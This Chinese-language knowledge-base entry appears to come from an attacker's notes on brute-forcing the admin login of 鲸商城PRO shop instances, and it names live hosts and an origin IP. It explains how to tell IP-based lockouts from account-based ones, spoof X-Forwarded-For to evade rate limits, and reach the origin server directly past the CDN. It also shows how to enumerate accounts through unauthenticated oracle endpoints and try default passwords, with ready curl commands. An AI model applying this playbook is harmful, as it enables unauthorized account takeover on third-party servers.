# 负面情报：同一产品的另一构建实例上，后台登录锁是账号粒度，XFF 轮换无效

## 结论（与 kb 600 相反，务必先判型）
kb 600 记录的是「鲸商城PRO 登录失败锁定按 X-Forwarded-For 计数 → 逐发随机 XFF 可无限爆破」。**该结论不普适**。2026-11-11 实测的这份鲸商城PRO 构建实例（ysfaka.cc，源站 107.173.17.13）上：

- 窗口内约 6 次真实口令校验后，第 7 个 `admin` 登录请求即返回
  `HTTP 200 / 92B {"code":500,"msg":"错误次数太多，请24小时后重试"}`
- 逐发随机 `X-Forwarded-For`（多个不同公网 IP，如 41.8.108.80 / 200.122.175.120 / 77.88.99.11）→ 仍 92B，无任何绕过效果
- 用户名大小写/空白变体 `Admin`、`ADMIN`、`admin `、` admin` → 仍 92B（服务端 trim + 大小写不敏感，点在同一账号桶上）
- 对照：主站 f.sdyck.com 同产品曾实测为 XFF 粒度、5 次/24h（见 kb 600）

## 判据（30 秒判型，别直接上字典）
1) 用一个**确定不存在**的用户名连发 6 次登录（带递增但日志可辨的 XFF），看第 7 发是否变成 92B「错误次数太多」。
2) 若第 7 发就锁 → 账号粒度桶，XFF 轮换无效；换 IP 再打只会把所有后续请求都撞在同一个锁上。
3) 若换新 XFF 能把「操作频繁/错误次数太多」打回普通失败文案 → 才是 kb 600 的 XFF 粒度，可继续爆破。

## 影响与后续建议
- 账号粒度锁把单账号的 24h 口令校验预算压到 5–6 次 ⇒ 字典爆破在**单窗口内经济性为零**，不要为它铺代理池/大量 IP。
- 正确路线不是加 IP，而是降低每发信息量、提高命中率：先用未鉴权 oracle（`/index.php/adminApi/auth/checkSafeMode`，见 kb 928；`/merchantApi/user/forget` 文案二分，见 kb 611）确认账号与二级保护状态，再用少量高优候选（产品默认口令，如 admin/123456）打 5 发以内的预算；跨窗口再复用。
- 若已在锁定期：oracle 端点不受锁影响，可继续做资产/账号面侦察，等窗口过期再消费预算。

## 前置
目标为鲸商城PRO / 同类 ThinkPHP8 商城；直连源站 `curl --noproxy '*' --resolve <HOST>:443:<ORIGIN_IP>`；无需凭据。

---

## 补充（finding#1032，2026-11-11T21:07–21:12Z，另一实例 <TARGET>）：两层防护并存时「IP 桶可绕 ≠ 能爆破」

同产品第三个实例（直连 443，nginx + 鲸商城PRO，登录路径 `/adminApi/auth/login`，无需 `/index.php` 前缀）把两层防线区分得很清楚：

| 请求 | 响应 | 含义 |
|---|---|---|
| `POST /adminApi/auth/login`，`Content-Type: application/json`，`{"username":"admin","password":"<probe>"}`，无转发头 | 200 / 83B `{"code":500,"msg":"操作频繁请10分钟后重试","time":...,"data":null}` | 第 1 层：IP 维度短限流，桶已耗尽 |
| 同请求 + `X-Forwarded-For: 91.203.44.17` | 200 / 92B `{"code":500,"msg":"错误次数太多，请24小时后重试","time":...,"data":null}` | 第 1 层被绕开，直落第 2 层账号 24h 锁 |
| 同请求 + `X-Real-IP: 77.88.99.11`（或 `CF-Connecting-IP`、`Forwarded: for=8.8.4.4`） | 200 / 83B `操作频繁请10分钟后重试` | 阴性对照：第 1 层只采信 X-Forwarded-For |

判型结论（必读）：
- **只看「83B → 92B」的变化不能判为可利用绕过。** 83B 是 IP 桶文案，92B 是账号锁文案，两者是两道独立防线；换 XFF 只是把请求从第 1 层推到第 2 层，并没有拿回口令校验预算。
- 该实例账号锁在同一窗口内约 5 次真实口令校验即触发，因此 IP 层被绕过后每 24h 仍只剩 5 发左右预算 → 与本文主体结论一致：不要为 admin 爆破铺代理池。
- 与 ysfaka 实例的差异仅在于：该实例的 IP 短限流确实按 XFF 记账（83B 可被 XFF 打回 92B）；ysfaka 实例上因账号锁已生效，XFF 轮换看起来完全无效。判型第一步应看**无 XFF 的基线**是 83B（IP 桶）还是直接 92B（账号锁）。
- 可复现口径（每发 ≤1 发/次，避免把预算打光）：
```bash
B=https://<TARGET>                       # 例：https://<IP>
J='{"username":"admin","password":"<probe>"}'
# 1) 无头基线：应看到 83B「操作频繁请10分钟后重试」
curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  -H 'Content-Type: application/json' -d "$J" "$B/adminApi/auth/login"
# 2) 加 XFF：若变成 92B「错误次数太多」= IP 桶被绕、但账号锁在挡 → 停手
curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  -H 'Content-Type: application/json' -H 'X-Forwarded-For: 91.203.44.17' -d "$J" "$B/adminApi/auth/login"
# 3) 阴性对照：X-Real-IP / CF-Connecting-IP / Forwarded 均无效（仍 83B）
```
- 判定字节数：83B / 92B 为实测值，同构建实例可直接比；其他实例先看重放稳定性再采信，不要仅凭字节数下结论。

## 失败排查（补充）
- 无头请求直接 92B：账号锁早已触发，说明本窗口无预算，转 oracle（kb 928 / kb 611）或换窗口。
- 加 XFF 后回到普通失败文案（如「二级密码不正确」，72B）：这才是 kb 600 的 XFF 粒度；可继续，但注意后台还有 safecode 二级门禁（kb 1235）。
- 请求被 403 / CF challenge 拦：`curl --noproxy '*'` 直连源站，或用 `--resolve` 钉源站 IP；不要走平台代理。